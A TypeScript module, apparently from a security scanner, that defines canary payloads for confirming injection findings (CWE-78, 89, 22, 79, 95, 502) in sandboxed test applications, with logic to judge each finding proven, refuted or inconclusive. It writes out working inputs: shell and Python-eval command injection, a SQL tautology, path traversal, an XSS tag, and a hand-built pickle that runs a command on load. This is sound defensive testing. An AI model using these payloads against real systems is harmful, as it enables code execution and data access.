/**
 * Canaries.
 *
 * One definition per CWE family, and the definitions are the whole of the
 * honesty guarantee, so they are written as three separate questions and never
 * as one:
 *
 *   effect   What a successful injection *leaves behind*. A file the payload's
 *            command created, a row from a seeded table that a query asking for
 *            something else returned, the raw marker in a response body.
 *   arrived  Positive evidence that the payload reached the code at all. The
 *            echoed command text, the query printed on an empty result, the
 *            escaped marker. Without this a case that truncated the payload
 *            before the sink would look like a refutation.
 *   verdict  `proven` needs the effect. `refuted` needs *arrival and no
 *            effect* — a case whose transformation dropped the payload is
 *            `inconclusive`, because nothing was tested.
 *
 * The asymmetry is deliberate: `proven` is a claim about behaviour we observed,
 * `refuted` is a claim that something did not happen, and the second claim is
 * only available when the driver can show the payload was there to happen.
 */

import type { ProofCwe } from '../types.js';

/** A CWE this mechanism has a definition for. */
export type RequestCwe = ProofCwe;

/** One request the driver made, and what the run saw around it. */
export interface Observation {
  /** Attempt id, unique within the plan. */
  id: string;
  channel: string;
  name: string;
  payload: string;
  status: number | null;
  body: string;
  /** Paths that appeared under the application tree or `/tmp` during the attempt. */
  created: string[];
  error?: string;
}

export interface PlantedFile {
  /** Path relative to the application root. Never absolute: the driver refuses one. */
  path: string;
  contents: string;
}

export interface Canary {
  cwe: RequestCwe;
  /** Payloads for one token, tried in order until one proves. */
  payloads: (token: string) => string[];
  /** Files planted in the application tree before the run. */
  plant?: (token: string) => PlantedFile[];
  /** The injection's effect. */
  effect: (observation: Observation, token: string) => boolean;
  /** Evidence the payload reached the response path at all. */
  arrived: (observation: Observation, token: string) => boolean;
  /** One line on what the effect means, for the record. */
  effectNote: string;
  /** One line on what counts as arrival, so a refutation can be audited. */
  arrivedNote: string;
  /** One line on what it means when neither happened, which is the common case. */
  missNote: string;
}

/**
 * Was the payload reflected as the value it was meant to be?
 *
 * A request that carried the payload percent-encoded can be echoed back still
 * encoded (`..%2Farniko-x.txt`). That is the driver's own transport showing up in
 * the response, not the sink receiving anything, so it must not count as arrival
 * — otherwise a handler that never decoded its cookie would be refuted on
 * evidence that only proves the header was delivered.
 */
function reflected(body: string, marker: string): boolean {
  if (!body.includes(marker)) return false;
  const encoded = encodeURIComponent(marker);
  // A marker with nothing to escape (`q8f3a1`) is its own encoded form, so the
  // guard only applies where the two differ.
  return encoded === marker || !body.includes(encoded);
}

/**
 * A protocol-0 pickle that runs a command when it is loaded.
 *
 * Written byte by byte rather than through a library, because the payload has to
 * be a string the driver can put in a header or a cookie: `cos\nsystem\n(` is
 * GLOBAL `os system` plus a MARK, `S'...'` pushes the command, and `tR.` builds
 * the call and stops. A deserialiser that reaches `pickle.loads` with this in
 * hand runs it.
 */
export function picklePayload(token: string): string {
  const command = `printf ARNIKO_${token} >/tmp/arniko-${token}.txt`;
  const bytes = Buffer.concat([Buffer.from('cos\nsystem\n(', 'latin1'), Buffer.from(`S'${command}'\n`, 'latin1'), Buffer.from('tR.', 'latin1')]);
  // Padding kept: `base64.urlsafe_b64decode` refuses a value whose length is not
  // a multiple of four, and an unpadded payload reads as "the deserialiser
  // rejected it" for every case rather than only for the ones that do.
  return bytes.toString('base64').replace(/\+/g, '-').replace(/\//g, '_');
}

/** Names a plantable file for a token; also what the effect predicate looks for. */
function traversalFile(token: string): string {
  return `arniko-${token}.txt`;
}

export const CANARIES: Record<RequestCwe, Canary> = {
  'CWE-78': {
    cwe: 'CWE-78',
    // The marker is written by the shell, not by the application: a file at a
    // path the payload chose is the effect, and `printf` keeps it free of the
    // quoting the surrounding case may add.
    payloads: (token) => [`q${token};printf ARNIKO_${token} >/tmp/arniko-${token}.txt`],
    effect: (observation, token) => observation.created.some((path) => path === `/tmp/arniko-${token}.txt`),
    arrived: (observation, token) => reflected(observation.body, `q${token}`),
    effectNote: `a file at /tmp/arniko-<token>.txt was created by the injected command, which no value that stayed inside the command's own quoting could do`,
    arrivedNote: 'the command text carrying the token appeared in the response, so the payload reached the process output',
    missNote: 'the command text carrying the token never appeared in the response, so the case dropped or quoted the value before the shell ran',
  },

  'CWE-89': {
    cwe: 'CWE-89',
    // Reading a row the query's own predicate excludes: the OWASP Python fixture
    // seeds USERS with `User01`, which a query asking for `bar` cannot return.
    payloads: () => [`' OR '1'='1`],
    effect: (observation) => observation.body.includes('User01'),
    arrived: (observation) => reflected(observation.body, `OR '1'='1`),
    effectNote: 'the response contained a row (`User01`) that the query the case issues cannot return, so the predicate was broken out of',
    arrivedNote: "the payload's predicate appeared in the response, so it reached the query",
    missNote: "the payload's predicate never appeared in the response, so the case never built a query that carried it",
  },

  'CWE-22': {
    cwe: 'CWE-22',
    // A planted file one directory above the directory the cases read from. Its
    // name carries the token so a path echoed back is recognisable, and its
    // contents carry it too, so a case that returns the file rather than its
    // name is equally recognisable.
    payloads: (token) => [`../${traversalFile(token)}`],
    plant: (token) => [{ path: traversalFile(token), contents: `ARNIKO-IN-${token}` }],
    effect: (observation, token) => {
      const body = observation.body;
      if (body.includes(`ARNIKO-IN-${token}`)) return true;
      const named = body.includes(traversalFile(token));
      const succeeded = /exists?\.|created\.|ready to write/i.test(body);
      const failed = /does not exist|doesn't exist|not allowed|invalid|denied|Problem /i.test(body);
      return named && succeeded && !failed;
    },
    arrived: (observation, token) => reflected(observation.body, `arniko-${token}`),
    effectNote: 'the file planted outside the directory the case reads from was returned or reported as readable, so the traversal left the intended directory',
    arrivedNote: 'the traversing path appeared in the response, so it reached the filesystem call',
    missNote: 'the traversing path never appeared in the response, so the case validated, truncated or rejected it before the filesystem call',
  },

  'CWE-79': {
    cwe: 'CWE-79',
    // Short on purpose: some cases truncate the value before it is written into
    // the page, and a marker that survives a 20-character truncation still
    // distinguishes "escaped" from "not delivered".
    payloads: (token) => [`<b q${token}>`],
    effect: (observation, token) => observation.body.includes(`<b q${token}>`),
    arrived: (observation, token) => reflected(observation.body, `q${token}`),
    effectNote: 'the raw tag appeared in the response body, so the value reached the page without escaping',
    arrivedNote: 'the marker appeared in the response body, so the payload was reflected',
    missNote: 'the marker never appeared in the response body, so the value did not reach the page at all',
  },

  'CWE-95': {
    cwe: 'CWE-95',
    payloads: (token) => [`__import__('os').system('printf ARNIKO_${token} >/tmp/arniko-${token}.txt')`],
    effect: (observation, token) => observation.created.some((path) => path === `/tmp/arniko-${token}.txt`),
    arrived: (observation, token) => reflected(observation.body, token),
    effectNote: 'the evaluated payload created a file, so the value was executed as code',
    arrivedNote: 'the marker appeared in the response, so the payload reached the evaluation',
    missNote: 'the marker never appeared in the response, so the case refused the value before evaluating it',
  },

  'CWE-502': {
    cwe: 'CWE-502',
    // The payload is a pickle, so the effect is whatever the unpickled object
    // did: a file at a path the token names.
    payloads: (token) => [picklePayload(token)],
    effect: (observation, token) => observation.created.some((path) => path === `/tmp/arniko-${token}.txt`),
    // A deserialiser that rejects the pickle says so without echoing it, and the
    // payload is base64 so it never appears in a response even when it worked.
    // There is therefore no arrival evidence for this family, which means it can
    // prove and cannot refute — and every miss stays `inconclusive`.
    arrived: () => false,
    effectNote: 'the unpickled payload created a file, so the deserialised object ran a command',
    arrivedNote: 'the deserialiser accepted the pickle, which is the only arrival evidence this family has',
    missNote: 'a rejected pickle is not echoed and the payload is base64, so nothing in the response distinguishes "rejected" from "never delivered": this family can prove and cannot refute',
  },

  'CWE-90': {
    cwe: 'CWE-90',
    payloads: () => [],
    effect: () => false,
    arrived: () => false,
    effectNote: 'unused: CWE-90 has no canary',
    arrivedNote: 'unused: CWE-90 has no canary',
    missNote: 'unused: CWE-90 has no canary',
  },

  'CWE-918': {
    cwe: 'CWE-918',
    // The function-level template owns this CWE: it starts its own loopback
    // listener. The request driver has no listener to receive a callback, so
    // there is nothing here that could observe the effect.
    payloads: () => [],
    effect: () => false,
    arrived: () => false,
    effectNote: 'unused: CWE-918 has no request-level canary',
    arrivedNote: 'unused: CWE-918 has no request-level canary',
    missNote: 'unused: CWE-918 has no request-level canary',
  },
};

/** Why a family cannot be decided, when it cannot. */
export function canaryRefusal(cwe: RequestCwe): string | null {
  if (cwe === 'CWE-90') {
    return 'no canary is defined for CWE-90: an LDAP injection is visible in the directory server\'s answer, and the sandbox has no network, so nothing in this run could observe the effect';
  }
  if (cwe === 'CWE-918') {
    return 'no canary is defined for CWE-918 at request level: an SSRF proof needs a listener the target calls back to, and the request driver has none; the function-level template starts one instead';
  }
  return null;
}

export type CanaryVerdict = 'proven' | 'refuted' | 'inconclusive';

export interface CanaryJudgement {
  verdict: CanaryVerdict;
  reason: string;
  /** The attempt that carried the proof, when there is one. */
  witness?: Observation;
  /** True when at least one request was answered by the application at all. */
  answered: boolean;
}

/**
 * Decide one finding from its attempts.
 *
 * Order matters: an effect anywhere wins, then arrival anywhere refutes, and
 * only a run with no effect and no arrival is inconclusive. Attempts that never
 * reached the application (transport error, 5xx) are skipped rather than read as
 * refutations, because a broken request proves nothing either way.
 */
export function judge(canary: Canary, observations: Observation[], token: string): CanaryJudgement {
  const answered = observations.filter((observation) => observation.status !== null && observation.status < 500);
  if (answered.length === 0) {
    const first = observations[0];
    const why = first?.error ?? (first?.status ? `the application answered HTTP ${first.status}` : 'no request completed');
    return { verdict: 'inconclusive', reason: `the target did not answer a usable response for this finding: ${why}`, answered: false };
  }
  const witness = answered.find((observation) => canary.effect(observation, token));
  if (witness) {
    return {
      verdict: 'proven',
      reason: `${canary.effectNote} (channel: ${witness.channel}${witness.name ? ` '${witness.name}'` : ''}, HTTP ${witness.status})`,
      witness,
      answered: true,
    };
  }
  const arrived = answered.find((observation) => canary.arrived(observation, token));
  if (arrived) {
    return {
      verdict: 'refuted',
      reason: `${canary.arrivedNote} on the ${arrived.channel} channel, and ${canary.effectNote.replace(/^the /, 'no ').replace(/^an /, 'no ')}`,
      witness: arrived,
      answered: true,
    };
  }
  return { verdict: 'inconclusive', reason: canary.missNote, answered: true };
}
